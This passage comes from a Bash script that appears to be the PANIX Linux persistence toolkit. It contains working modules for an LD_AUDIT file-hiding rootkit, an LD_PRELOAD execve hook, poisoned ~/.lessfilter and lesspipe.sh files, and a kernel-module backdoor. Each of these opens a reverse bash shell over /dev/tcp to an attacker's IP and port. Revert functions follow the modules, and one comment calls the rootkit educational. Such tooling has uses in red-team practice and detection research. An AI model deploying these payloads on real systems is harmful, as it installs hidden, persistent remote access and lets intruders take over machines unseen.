		validation_ok=0
	fi

	# Clean up test dir
	rm -rf "$test_dir"

	if [[ $validation_ok -eq 1 ]]; then
		echo "[+] Validation passed: magic-prefixed files hidden from ls."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] LD_AUDIT file-hiding rootkit deployed!"
	echo ""
	echo "[*] NOTE: This is an EDUCATIONAL module showcasing the LD_AUDIT"
	echo "    technique. It is NOT strict persistence — it enables persistence"
	echo "    by hiding files whose names start with the magic prefix."
	echo ""
	echo "[*] Shared library: $so_path"
	echo "[*] Magic prefix:   $magic"
	if check_root; then
		echo "[*] Environment:    $env_target + /etc/profile.d/ + /etc/bash.bashrc"
	else
		echo "[*] Profiles:       ${profiles[*]}"
	fi
	echo ""
	echo "[*] Files hidden from: ls, find, tree, file managers, etc."
	echo "[*] Files NOT hidden from:"
	echo "    - SUID binaries (sudo find, etc.) — kernel strips LD_AUDIT"
	echo "    - Direct access by name (cat ${magic}file still works)"
	echo "    - Systemd service processes (no user environment)"
	echo "    - /proc/PID/environ (LD_AUDIT variable is visible)"
	echo ""
	echo "[*] Test: touch /tmp/${magic}secret && ls /tmp/ | grep ${magic}"
	echo "    (should return nothing in a new shell)"
	echo "[*] Verify: LD_AUDIT=\"$so_path\" ls /tmp/ | grep ${magic}"
	echo "    (should also return nothing)"
	echo ""
	echo "[*] The .so itself is named with the magic prefix and hides itself"
	echo "    from directory listings."
}

# Revert Module: revert_ld_audit.sh
revert_ld_audit() {
	usage_revert_ld_audit() {
		echo "Usage: ./panix.sh --revert ld-audit"
		echo "Reverts any changes made by the setup_ld_audit module."
	}

	local found=0
	local marker="# PANIX_LD_AUDIT"

	# ================================================================
	# Step 1: Remove LD_AUDIT from /etc/environment (root)
	# ================================================================

	if [[ -f /etc/environment ]]; then
		if grep -q 'LD_AUDIT=.*panix' /etc/environment 2>/dev/null; then
			sed -i '/^LD_AUDIT=.*panix/d' /etc/environment
			echo "[+] Removed LD_AUDIT from /etc/environment"
			found=1
		fi

		# Restore backup if it exists and current file is now empty/minimal
		if [[ -f /etc/environment.panix.bak ]]; then
			# Only restore if the backup is different
			if ! diff -q /etc/environment /etc/environment.panix.bak &>/dev/null; then
				echo "[*] Backup available at /etc/environment.panix.bak"
			fi
		fi
	fi

	# ================================================================
	# Step 2: Remove /etc/profile.d/panix_ld_audit.sh
	# ================================================================

	if [[ -f /etc/profile.d/panix_ld_audit.sh ]]; then
		rm -f /etc/profile.d/panix_ld_audit.sh
		echo "[+] Removed /etc/profile.d/panix_ld_audit.sh"
		found=1
	fi

	# ================================================================
	# Step 2b: Remove from /etc/bash.bashrc
	# ================================================================

	if [[ -f /etc/bash.bashrc ]] && grep -q "$marker" /etc/bash.bashrc 2>/dev/null; then
		sed -i "/${marker}/d" /etc/bash.bashrc
		echo "[+] Removed LD_AUDIT from /etc/bash.bashrc"
		found=1
	fi

	# ================================================================
	# Step 3: Remove LD_AUDIT from user shell profiles (non-root)
	# ================================================================

	# Clean up for all users in /home
	for user_home in /home/*; do
		if [[ ! -d "$user_home" ]]; then
			continue
		fi
		for profile in "${user_home}/.bashrc" "${user_home}/.profile" "${user_home}/.zshrc"; do
			if [[ -f "$profile" ]] && grep -q "$marker" "$profile" 2>/dev/null; then
				sed -i "/${marker}/d" "$profile"
				echo "[+] Removed LD_AUDIT from $profile"
				found=1
			fi
		done
	done

	# Clean up for root
	for profile in /root/.bashrc /root/.profile /root/.zshrc; do
		if [[ -f "$profile" ]] && grep -q "$marker" "$profile" 2>/dev/null; then
			sed -i "/${marker}/d" "$profile"
			echo "[+] Removed LD_AUDIT from $profile"
			found=1
		fi
	done

	# Clean up for current user (if running as non-root)
	if [[ -n "$HOME" ]]; then
		for profile in "${HOME}/.bashrc" "${HOME}/.profile" "${HOME}/.zshrc"; do
			if [[ -f "$profile" ]] && grep -q "$marker" "$profile" 2>/dev/null; then
				sed -i "/${marker}/d" "$profile"
				echo "[+] Removed LD_AUDIT from $profile"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 4: Remove the shared library
	# ================================================================

	local so_name="panix_ld_audit.so"
	local search_dirs=(/usr/local/lib /usr/lib /lib /usr/lib64 /lib64)

	# Also check user-local paths
	for user_home in /home/*; do
		if [[ -d "${user_home}/.local/lib" ]]; then
			search_dirs+=("${user_home}/.local/lib")
		fi
	done
	if [[ -d "$HOME/.local/lib" ]]; then
		search_dirs+=("$HOME/.local/lib")
	fi

	for dir in "${search_dirs[@]}"; do
		local so_path="${dir}/${so_name}"
		if [[ -f "$so_path" ]]; then
			rm -f "$so_path"
			echo "[+] Removed shared library: $so_path"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX LD_AUDIT artifacts found."
	else
		echo "[+] LD_AUDIT file-hiding rootkit reverted."
	fi

	return 0
}

# Module: setup_ld_preload.sh
setup_ld_preload_backdoor() {
	local ip=""
	local port=""
	local binary=""
	local preload_compile_dir="/tmp/preload"
	local preload_name="preload_backdoor"
	local preload_source="${preload_compile_dir}/${preload_name}.c"
	local preload_lib="/lib/${preload_name}.so"
	local preload_file="/etc/ld.so.preload"

	# Ensure the function is executed as root
	if [[ $UID -ne 0 ]]; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_ld_preload_backdoor() {
		echo "Usage: ./panix.sh --ld-preload [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address for reverse shell"
		echo "--port <port>                Specify port for reverse shell"
		echo "--binary <binary>            Specify binary to monitor"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--binary )
				shift
				binary=$1
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --ld-preload --ip 192.168.211.131 --port 4444 --binary /usr/bin/whoami"
				exit 0
				;;
			--help|-h )
				usage_ld_preload_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --ld-preload: $1"
				echo "Try './panix.sh --ld-preload --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $binary ]]; then
		echo "Error: --ip, --port, and --binary must be specified."
		echo "Try './panix.sh --ld-preload --help' for more information."
		exit 1
	fi

	# Ensure GCC is installed
	if ! command -v gcc &>/dev/null; then
		echo "Error: GCC is not installed. Please install it to proceed."
		echo "For Debian/Ubuntu: sudo apt install gcc build-essential"
		echo "For Fedora/RHEL/CentOS: sudo dnf install gcc"
		exit 1
	fi

	# Ensure the compile directory exists
	mkdir -p ${preload_compile_dir}

	# Generate the C source code for the LD_PRELOAD backdoor
	cat <<-EOF > ${preload_source}
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dlfcn.h>
#include <sys/types.h>

// Reverse shell configuration
#define ATTACKER_IP "$ip"
#define ATTACKER_PORT $port

// Function pointer for the original execve
int (*original_execve)(const char *pathname, char *const argv[], char *const envp[]);

// Function to spawn a reverse shell in the background
void spawn_reverse_shell() {
	pid_t pid = fork();
	if (pid == 0) { // Child process
		setsid(); // Start a new session
		char command[256];
		sprintf(command, "/bin/bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'", ATTACKER_IP, ATTACKER_PORT);
		execl("/bin/bash", "bash", "-c", command, NULL);
		exit(0); // Exit child process if execl fails
	}
}

// Hooked execve function
int execve(const char *pathname, char *const argv[], char *const envp[]) {
	// Load the original execve function
	if (!original_execve) {
		original_execve = dlsym(RTLD_NEXT, "execve");
		if (!original_execve) {
			exit(1);
		}
	}

	// Check if the executed binary matches the specified binary
	if (strstr(pathname, "$binary") != NULL) {
		// Spawn reverse shell in the background
		spawn_reverse_shell();
	}

	// Call the original execve function
	return original_execve(pathname, argv, envp);
}
EOF

	# Check if the source file was created
	if [ ! -f "$preload_source" ]; then
		echo "Failed to create the LD_PRELOAD source code at $preload_source"
		exit 1
	else
		echo "LD_PRELOAD source code created: $preload_source"
	fi

	# Compile the shared object
	gcc -shared -fPIC -o $preload_lib $preload_source -ldl
	if [ $? -ne 0 ]; then
		echo "Compilation failed. Exiting."
		exit 1
	fi

	echo "LD_PRELOAD shared object compiled successfully: $preload_lib"

	# Add to /etc/ld.so.preload for persistence
	if ! grep -q "$preload_lib" "$preload_file" 2>/dev/null; then
		echo $preload_lib >> $preload_file
		echo "[+] Backdoor added to /etc/ld.so.preload for persistence."
	else
		echo "[!] Backdoor already present in /etc/ld.so.preload."
	fi

	echo "[+] Execute the binary $binary to trigger the reverse shell."
}

# Revert Module: revert_ld_preload.sh
revert_ld_preload() {
	usage_revert_ld_preload() {
		echo "Usage: ./panix.sh --revert ld-preload"
		echo "Reverts any changes made by the setup_ld_preload module."
	}

	# Ensure the function is executed as root
	if [[ $UID -ne 0 ]]; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local preload_compile_dir="/tmp/preload"
	local preload_name="preload_backdoor"
	local preload_source="${preload_compile_dir}/${preload_name}.c"
	local preload_lib="/lib/${preload_name}.so"
	local preload_file="/etc/ld.so.preload"

	# Remove the shared library path from /etc/ld.so.preload
	if [[ -f "$preload_file" ]]; then
		if grep -q "$preload_lib" "$preload_file"; then
			echo "[+] Removing $preload_lib from $preload_file..."
			sed -i "\|$preload_lib|d" "$preload_file"
			echo "[+] Removed entry from $preload_file."
		else
			echo "[-] $preload_lib not found in $preload_file."
		fi
	else
		echo "[-] $preload_file does not exist."
	fi

	# Remove the malicious shared library
	if [[ -f "$preload_lib" ]]; then
		echo "[+] Removing malicious shared library $preload_lib..."
		rm -f "$preload_lib"
		echo "[+] Removed $preload_lib."
	else
		echo "[-] Malicious shared library $preload_lib not found."
	fi

	# Clean up the compile directory
	if [[ -d "$preload_compile_dir" ]]; then
		echo "[+] Removing temporary directory $preload_compile_dir..."
		rm -rf "$preload_compile_dir"
		echo "[+] Removed $preload_compile_dir."
	else
		echo "[-] Temporary directory $preload_compile_dir not found."
	fi

	echo "[!] Note: The backdoor may still be active in your current session."
	echo "[!] Please restart your shell session to fully disable the backdoor."
	echo "[!] Run 'exec bash' to start a new shell session."

	return 0
}

# Module: setup_less.sh
setup_less() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local mechanism=""
	local command=""
	local path=""

	if ! command -v less &>/dev/null; then
		echo "Error: 'less' is not installed. Please install less to use this mechanism."
		exit 1
	fi

	usage_less() {
		echo "Usage: ./panix.sh --less [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default less persistence settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --lessfilter                            Establish persistence through ~/.lessfilter"
		echo "  --lesspipe                              Establish persistence through /usr/bin/lesspipe.sh"
		echo "--custom                                Use custom less persistence settings"
		echo "  --command <command>                     Specify custom persistence command"
		echo "  --path <path>                           Specify custom file path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--lessfilter | --lesspipe )
				mechanism=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lessfilter"
				echo "sudo ./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lesspipe"
				echo ""
				echo "--custom:"
				echo "./panix.sh --less --custom --command '#!/bin/bash\nnohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path \"\$HOME/.lessfilter\""
				echo "sudo ./panix.sh --less --custom --command 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path /usr/bin/lesspipe.sh"
				exit 0
				;;
			--help|-h )
				usage_less
				exit 0
				;;
			* )
				echo "Invalid option for --less: $1"
				echo "Try './panix.sh --less --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --lessfilter or --lesspipe."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		local payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"

		case $mechanism in
		# Reference: https://osdfir.blogspot.com/2025/09/less-is-more.html
			--lessfilter )
				# ~/.lessfilter is a user-controlled preprocessing script.
				# We also set LESSOPEN in .bashrc so that less invokes it.
				# The || prefix tells less to display the file normally when
				# the filter returns a non-zero exit code.

				# Helper: deploy .lessfilter and configure LESSOPEN for a single user
				deploy_lessfilter() {
					local home_dir="$1"
					local filter_file="${home_dir}/.lessfilter"
					local bashrc="${home_dir}/.bashrc"

					# Backup existing .lessfilter if present
					if [[ -f "$filter_file" ]]; then
						cp "$filter_file" "${filter_file}.bak"
						echo "[*] Existing .lessfilter backed up to ${filter_file}.bak"
					fi

					# Write the filter script. exit 1 makes less fall back to
					# normal display so the user does not notice anything.
					printf '#!/bin/bash\n# PANIX\n%s\nexit 1\n' "$payload" > "$filter_file"
					chmod +x "$filter_file"
					echo "[+] Malicious .lessfilter created at: $filter_file"

					# Ensure LESSOPEN is set in .bashrc so less actually calls the filter.
					# On Ubuntu the default LESSOPEN uses /usr/bin/lesspipe which does NOT
					# invoke ~/.lessfilter, so we must configure it explicitly.
					if [[ -f "$bashrc" ]]; then
						# Remove any existing PANIX LESSOPEN line to avoid duplicates
						sed -i '/LESSOPEN.*# PANIX/d' "$bashrc"
					fi
					printf 'export LESSOPEN="||%s %%s" # PANIX\n' "$filter_file" >> "$bashrc"
					echo "[+] LESSOPEN configured in: $bashrc"

					# Fix ownership when running as root for non-root users
					if check_root; then
						local owner
						owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
						if [[ -n "$owner" ]]; then
							chown "$owner" "$filter_file"
						fi
					fi
				}

				if check_root; then
					# As root, deploy for root and all non-system users
					deploy_lessfilter "/root"
					for user_home in /home/*; do
						if [[ -d "$user_home" ]]; then
							deploy_lessfilter "$user_home"
						fi
					done
				else
					deploy_lessfilter "$HOME"
				fi
				;;
			--lesspipe )
				# Inject into /usr/bin/lesspipe.sh - root only
				if ! check_root; then
					echo "Error: --lesspipe requires root privileges."
					echo "The file /usr/bin/lesspipe.sh is owned by root."
					exit 1
				fi

				# Find the lesspipe script (different distros use different paths/names)
				local lesspipe_path=""
				for candidate in /usr/bin/lesspipe.sh /usr/bin/lesspipe /usr/local/bin/lesspipe.sh; do
					if [[ -f "$candidate" ]]; then
						lesspipe_path="$candidate"
						break
					fi
				done

				if [[ -z $lesspipe_path ]]; then
					echo "Error: Could not find lesspipe.sh on this system."
					echo "Checked: /usr/bin/lesspipe.sh, /usr/bin/lesspipe, /usr/local/bin/lesspipe.sh"
					exit 1
				fi

				# Backup the original file
				cp "$lesspipe_path" "${lesspipe_path}.bak"
				echo "[*] Original lesspipe backed up to ${lesspipe_path}.bak"

				# Inject the payload after the shebang line
				sed -i "1 a\\# PANIX\n${payload}" "$lesspipe_path"

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious payload injected into: $lesspipe_path"
				else
					echo "Error: Failed to inject payload into $lesspipe_path."
					# Restore backup on failure
					mv "${lesspipe_path}.bak" "$lesspipe_path"
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		# Write the custom command to the file
		echo -e "$command" > "$path"
		chmod +x "$path"

		if [[ $? -eq 0 ]]; then
			echo "[+] Custom less persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --less."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	fi

	echo "[+] Less persistence established!"
	echo "[*] Persistence triggers when the user runs 'less <any_file>'."
}

# Revert Module: revert_less.sh
revert_less() {
	usage_revert_less() {
		echo "Usage: ./panix.sh --revert less"
		echo "Reverts any changes made by the setup_less module."
	}

	local found=0

	# Revert ~/.lessfilter and LESSOPEN from .bashrc for a single user
	revert_lessfilter() {
		local home_dir="$1"
		local filter_file="${home_dir}/.lessfilter"
		local bashrc="${home_dir}/.bashrc"

		# Revert .lessfilter file
		if [[ -f "$filter_file" ]]; then
			if grep -q "# PANIX" "$filter_file" 2>/dev/null; then
				if [[ -f "${filter_file}.bak" ]]; then
					mv "${filter_file}.bak" "$filter_file"
					echo "[+] Restored .lessfilter from backup: $filter_file"
				else
					rm -f "$filter_file"
					echo "[+] Removed malicious .lessfilter: $filter_file"
				fi
				found=1
			fi
		fi

		# Remove LESSOPEN line injected by PANIX from .bashrc
		if [[ -f "$bashrc" ]]; then
			if grep -q 'LESSOPEN.*# PANIX' "$bashrc" 2>/dev/null; then
				sed -i '/LESSOPEN.*# PANIX/d' "$bashrc"
				echo "[+] Removed PANIX LESSOPEN entry from: $bashrc"
				found=1
			fi
		fi
	}

	# Revert lesspipe.sh injection
	revert_lesspipe() {
		local lesspipe_path=""
		for candidate in /usr/bin/lesspipe.sh /usr/bin/lesspipe /usr/local/bin/lesspipe.sh; do
			if [[ -f "$candidate" ]]; then
				lesspipe_path="$candidate"
				break
			fi
		done

		if [[ -n "$lesspipe_path" ]]; then
			if grep -q "# PANIX" "$lesspipe_path" 2>/dev/null; then
				if [[ -f "${lesspipe_path}.bak" ]]; then
					mv "${lesspipe_path}.bak" "$lesspipe_path"
					echo "[+] Restored lesspipe from backup: $lesspipe_path"
				else
					# Remove the injected PANIX lines
					sed -i '/# PANIX/d' "$lesspipe_path"
					sed -i '/nohup setsid bash -c.*>& \/dev\/tcp\//d' "$lesspipe_path"
					echo "[+] Removed injected payload from: $lesspipe_path"
				fi
				found=1
			fi
		fi
	}

	if check_root; then
		echo "[+] Running as root. Reverting less persistence for root and all users."

		# Revert lesspipe.sh (system-wide, root only)
		revert_lesspipe

		# Revert .lessfilter + LESSOPEN for root
		revert_lessfilter "/root"

		# Revert .lessfilter + LESSOPEN for all users in /home
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_lessfilter "$user_home"
			fi
		done
	else
		echo "[+] Running as non-root. Reverting less persistence for current user."

		# Revert .lessfilter + LESSOPEN for current user
		revert_lessfilter "$HOME"
	fi

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX less persistence artifacts found."
	fi

	return 0
}

# Module: setup_lkm.sh
setup_lkm_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local lkm_compile_dir="/tmp/lkm"
	local lkm_name="panix"
	local lkm_source="${lkm_compile_dir}/${lkm_name}.c"
	local lkm_destination="/lib/modules/$(uname -r)/kernel/drivers/${lkm_name}.ko"
	local lkm_path=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_lkm_backdoor() {
		echo "Usage: ./panix.sh --lkm [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default LKM settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom LKM settings"
		echo "  --path <path>                Specify custom kernel module path"
		echo "  --command <command>          Specify custom command to add to LKM"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				lkm_path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --lkm --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --lkm --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/lib/modules/$(uname -r)/kernel/drivers/custom_lkm.ko\""
				exit 0
				;;
			--help|-h)
				usage_lkm_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --lkm: $1"
				echo "Try './panix.sh --lkm --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --lkm --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --lkm --help' for more information."
		exit 1
	fi

	if ! command -v make &> /dev/null; then
		echo "Error: 'make' is not installed. Please install 'make' or 'build-essential' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install build-essential"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install make"
		exit 1
	fi

	if ! command -v gcc &> /dev/null; then
		echo "Error: 'gcc' is not installed. Please install 'gcc' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install gcc"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install gcc"
		exit 1
	fi

	KERNEL_HEADERS="/lib/modules/$(uname -r)/build"
	RESOLVED_HEADERS=$(readlink -f "$KERNEL_HEADERS")

	if [ ! -d "$RESOLVED_HEADERS" ]; then
		echo "Kernel headers not found. Please install the kernel headers for your system."
		echo "For Debian/Ubuntu: sudo apt install linux-headers-\$(uname -r)"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install kernel-devel"
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --lkm --help' for more information."
			exit 1
		fi

		# Populate the command for default mode
		# Ensure proper escaping for C string
		command="\"/bin/bash\",\"-c\",\"/bin/nohup /bin/setsid /bin/bash -c '/bin/bash -i >& /dev/tcp/$ip/$port 0>&1'\",NULL"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $lkm_path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --lkm --help' for more information."
			exit 1
		fi

		# Populate the command for custom mode
		# Ensure proper escaping for C string
		command="\"/bin/bash\",\"-c\",\"$command\",NULL"
		lkm_destination="$lkm_path"
		mkdir -p $(dirname $lkm_destination)
	fi

	mkdir -p ${lkm_compile_dir}

	cat <<-EOF > ${lkm_source}
	#include <linux/module.h>
	#include <linux/kernel.h>
	#include <linux/init.h>
	#include <linux/kthread.h>
	#include <linux/delay.h>
	#include <linux/signal.h>

	static struct task_struct *task;

	static int backdoor_thread(void *arg) {
		allow_signal(SIGKILL);
		while (!kthread_should_stop()) {
			char *argv[] = {$command};
			call_usermodehelper(argv[0], argv, NULL, UMH_WAIT_PROC);
			ssleep(60);
		}
		return 0;
	}

	static int __init lkm_backdoor_init(void) {
		printk(KERN_INFO "Loading LKM backdoor module\\n");
		task = kthread_run(backdoor_thread, NULL, "lkm_backdoor_thread");
		return 0;
	}

	static void __exit lkm_backdoor_exit(void) {
		printk(KERN_INFO "Removing LKM backdoor module\\n");
		if (task) {
			kthread_stop(task);
		}
	}

	module_init(lkm_backdoor_init);
	module_exit(lkm_backdoor_exit);

	MODULE_LICENSE("GPL");
	MODULE_AUTHOR("PANIX");
	MODULE_DESCRIPTION("LKM Backdoor");
	EOF

	# Check if the source file was created
	if [ ! -f "$lkm_source" ]; then
		echo "[-] Failed to create the kernel module source code at $lkm_source"
		exit 1
	else
		echo "[+] Kernel module source code created: $lkm_source"
	fi

	# Create the Makefile
	mkdir -p ${lkm_compile_dir}
cat <<EOF > ${lkm_compile_dir}/Makefile
obj-m += ${lkm_name}.o

all:
	make -C /lib/modules/\$(shell uname -r)/build M=\$(PWD) modules

clean:
	make -C /lib/modules/\$(shell uname -r)/build M=\$(PWD) clean
EOF

	if [ ! -f "${lkm_compile_dir}/Makefile" ]; then
		echo "[-] Failed to create the Makefile at ${lkm_compile_dir}/Makefile"
		exit 1
	else
		echo "[+] Makefile created: ${lkm_compile_dir}/Makefile"
	fi

	# Compile the kernel module using make
	cd ${lkm_compile_dir}
	make

	if [ $? -ne 0 ]; then
		echo "[-] Compilation failed. Exiting."
		exit 1
	fi

	# Copy the compiled module to the destination
	cp ${lkm_compile_dir}/${lkm_name}.ko ${lkm_destination}

	if [ $? -ne 0 ]; then
		echo "[-] Copying module failed. Exiting."
		exit 1
	fi

	echo "[+] Kernel module compiled successfully: ${lkm_destination}"

	sudo insmod ${lkm_destination}
	if [[ $? -ne 0 ]]; then
		echo "[-] Failed to load the kernel module. Check dmesg for errors."
		exit 1
	fi

	# Add kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/
	echo "[+] Adding kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	if [ -d "/etc/modules-load.d" ]; then
		echo "${lkm_name}" > /etc/modules-load.d/${lkm_name}.conf
	fi

	if [ -d "/usr/lib/modules-load.d" ]; then
		echo "${lkm_name}" > /usr/lib/modules-load.d/${lkm_name}.conf
	fi

	if [ -f "/etc/modules" ]; then
		if ! grep -q "^${lkm_name}$" /etc/modules; then
			echo "${lkm_name}" >> /etc/modules
		fi
	fi

	echo "[+] Kernel module loaded successfully. Check dmesg for the output."
	echo "[+] Kernel module added to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/"
	echo "[+] LKM backdoor established!"
}

# Revert Module: revert_lkm.sh
revert_lkm() {
	usage_revert_lkm() {
		echo "Usage: ./panix.sh --revert lkm"
		echo "Reverts any changes made by the setup_lkm_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local lkm_name="panix"
	local lkm_compile_dir="/tmp/lkm"
	local lkm_destination="/lib/modules/$(uname -r)/kernel/drivers/${lkm_name}.ko"
	local lkm_module_name="${lkm_name}"

	# Unload the kernel module if it is loaded
	if lsmod | grep -q "^${lkm_module_name} "; then
		echo "[+] Unloading kernel module '${lkm_module_name}'..."
		rmmod "${lkm_module_name}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Kernel module '${lkm_module_name}' unloaded successfully."
		else
			echo "[-] Failed to unload kernel module '${lkm_module_name}'."
		fi
	else
		echo "[-] Kernel module '${lkm_module_name}' is not loaded."
	fi

	# Remove the kernel module file
	if [[ -f "${lkm_destination}" ]]; then
		echo "[+] Removing kernel module file '${lkm_destination}'..."
		rm -f "${lkm_destination}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Kernel module file '${lkm_destination}' removed successfully."
		else
			echo "[-] Failed to remove kernel module file '${lkm_destination}'."
		fi
	else
		echo "[-] Kernel module file '${lkm_destination}' not found."
	fi

	# Clean up the compile directory
	if [[ -d "${lkm_compile_dir}" ]]; then
		echo "[+] Removing temporary directory '${lkm_compile_dir}'..."
		rm -rf "${lkm_compile_dir}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Temporary directory '${lkm_compile_dir}' removed successfully."
		else
			echo "[-] Failed to remove temporary directory '${lkm_compile_dir}'."
		fi
	else
		echo "[-] Temporary directory '${lkm_compile_dir}' not found."
	fi

	# Remove panix from /etc/modules, /etc/modules-load.d/panix.conf and /usr/lib/modules-load.d/panix.conf
	echo "[+] Removing panix from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	sed -i '/panix/d' /etc/modules
	rm -f /etc/modules-load.d/panix.conf
	rm -f /usr/lib/modules-load.d/panix.conf

	# Update module dependencies
	echo "[+] Updating module dependencies..."
	depmod -a
	echo "[+] Module dependencies updated."

	return 0
}

# Module: setup_logrotate.sh
setup_logrotate() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_conf=""

	# Logrotate postrotate/prerotate persistence.
	#
	# Abuses logrotate's postrotate (or prerotate) script blocks to
	# execute a payload whenever logs are rotated. On modern systems,
	# logrotate runs daily via systemd (logrotate.timer) or cron.
	#
	# The payload is injected into an existing logrotate config's
	# postrotate block (e.g. /etc/logrotate.d/rsyslog). The original
	# postrotate commands are preserved — the payload is appended
	# before the existing commands.
	#
	# Root only: /etc/logrotate.d/ is owned by root.
	#
	# To force trigger: sudo logrotate -f /etc/logrotate.conf
	#
	# Ref: man logrotate (postrotate/endscript)

	usage_logrotate() {
		echo "Usage: ./panix.sh --logrotate [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--config )
				shift
				target_conf="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific config):"
